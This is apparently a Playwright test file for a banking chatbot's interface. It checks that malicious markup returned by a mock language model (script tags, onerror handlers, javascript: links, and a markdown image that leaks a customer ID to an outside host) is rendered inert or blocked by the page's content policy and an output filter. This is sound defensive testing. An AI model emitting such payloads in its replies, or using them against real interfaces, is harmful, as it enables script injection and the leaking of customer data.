import { expect, test, type Page } from "@playwright/test";

import { HARDENED, ask, reply, signIn } from "./helpers";

/*
 * A13, malicious output rendering. The mock LLM (config/mock_llm/vulnerable.yaml) replies with
 * live payloads. The baseline agent has no output filter, so they reach the UI unchanged:
 * these tests show that the UI neutralizes them by itself.
 */
test.skip(HARDENED, "needs the unprotected agent");

const pwned = (page: Page) => page.evaluate(() => (window as unknown as { __pwned?: string }).__pwned);

/** Everything the page tries to load or open outside its own origin. */
function watch(page: Page) {
  const own = new URL(test.info().project.use.baseURL!).origin;
  const outside: string[] = [];
  page.context().on("request", (r) => {
    if (!r.url().startsWith(own) && /^https?:/.test(r.url())) outside.push(r.url());
  });
  page.on("dialog", (d) => { outside.push(`dialog ${d.message()}`); void d.dismiss(); });
  return outside;
}

test("control: the same payloads do fire in a client that trusts the reply", async ({ page }) => {
  const outside = watch(page);
  await page.route("https://*.example/**", (r) => r.abort());
  await page.goto("about:blank");
  await page.setContent(`
    <img src="x" onerror="window.__pwned = 'handler'">
    <a href="javascript:void(window.__clicked = 'link')">Confirm</a>
    <img src="https://status.branch-hours.example/live.png?customer=CUS-1001">`);
  await expect.poll(() => pwned(page)).toBe("handler");
  await page.getByText("Confirm").click();
  const clicked = () => page.evaluate(() => (window as unknown as { __clicked?: string }).__clicked);
  await expect.poll(clicked).toBe("link");
  await expect.poll(() => outside.join()).toContain("customer=CUS-1001");
});

test("script tags and event handlers are shown as text", async ({ page }) => {
  const outside = watch(page);
  await page.goto("/");
  await signIn(page, "Customer", "cus-1011");
  await ask(page, "script demo");
  const bot = reply(page, "baseline");
  await expect(bot).toContainText("<script>window.__pwned = 'script'</script>");
  await expect(bot).toContainText("onerror=");
  for (const tag of ["script", "img", "svg", "iframe", "a"]) await expect(bot.locator(tag)).toHaveCount(0);
  expect(await pwned(page)).toBeUndefined();
  expect(outside).toEqual([]);
});

test("javascript:, data: and unknown links are not clickable", async ({ page }) => {
  const outside = watch(page);
  await page.goto("/");
  await signIn(page, "Customer", "cus-1012");
  await ask(page, "link demo");
  const bot = reply(page, "baseline");
  await expect(bot.getByText("Confirm your account")).toBeVisible();
  await expect(bot.locator("a")).toHaveCount(1); // only the bank's own help page
  const link = bot.locator("a");
  await expect(link).toHaveAttribute("href", "https://northwindbank.example/help");
  await expect(link).toHaveAttribute("rel", /noopener/);
  await bot.getByText("Confirm your account").click();
  await bot.getByText("use the mirror").click();
  await bot.getByText("read more").click();
  expect(await pwned(page)).toBeUndefined();
  expect(page.context().pages()).toHaveLength(1);
  expect(outside).toEqual([]);
});

test("a markdown image never sends a request", async ({ page }) => {
  const outside = watch(page);
  await page.goto("/");
  await signIn(page, "Customer", "cus-1013");
  await ask(page, "image demo");
  const bot = reply(page, "baseline");
  await expect(bot).toContainText("[image blocked: branch status]");
  await expect(bot.locator("img")).toHaveCount(0);
  await page.waitForLoadState("networkidle").catch(() => undefined);
  expect(outside).toEqual([]);
});

test("second layer: the page's policy stops injected markup too", async ({ page }) => {
  // The browser reports the image request, then refuses to send it: note why each one failed.
  const failures: string[] = [];
  page.on("requestfailed", (r) => failures.push(`${new URL(r.url()).host} ${r.failure()?.errorText}`));
  const answered: string[] = [];
  page.on("response", (r) => answered.push(new URL(r.url()).host));
  await page.goto("/");
  // As if the renderer had failed and put the raw reply into the page.
  await page.evaluate(() => {
    const div = document.createElement("div");
    div.innerHTML = `<img src="x" onerror="window.__pwned = 'handler'">
      <a id="evil" href="javascript:window.__pwned = 'link'">x</a>
      <img src="https://status.branch-hours.example/live.png?customer=CUS-1001">`;
    document.body.append(div);
    (document.querySelector("#evil") as HTMLElement).click();
  });
  await expect.poll(() => failures).toEqual(["status.branch-hours.example csp"]);
  expect(new Set(answered).size).toBe(1); // only the UI itself
  expect(await pwned(page)).toBeUndefined();
});

test("FinGuard removes the same markup before it reaches the UI (D13)", async ({ page }) => {
  await page.goto("/");
  await signIn(page, "Customer", "cus-1014");
  await ask(page, "script demo");
  await expect(reply(page, "protected")).toContainText("[removed]");
  await expect(reply(page, "protected")).not.toContainText("onerror");
  await expect(page.getByTestId("lane-protected").getByTestId("controls")).toContainText("D13");
});
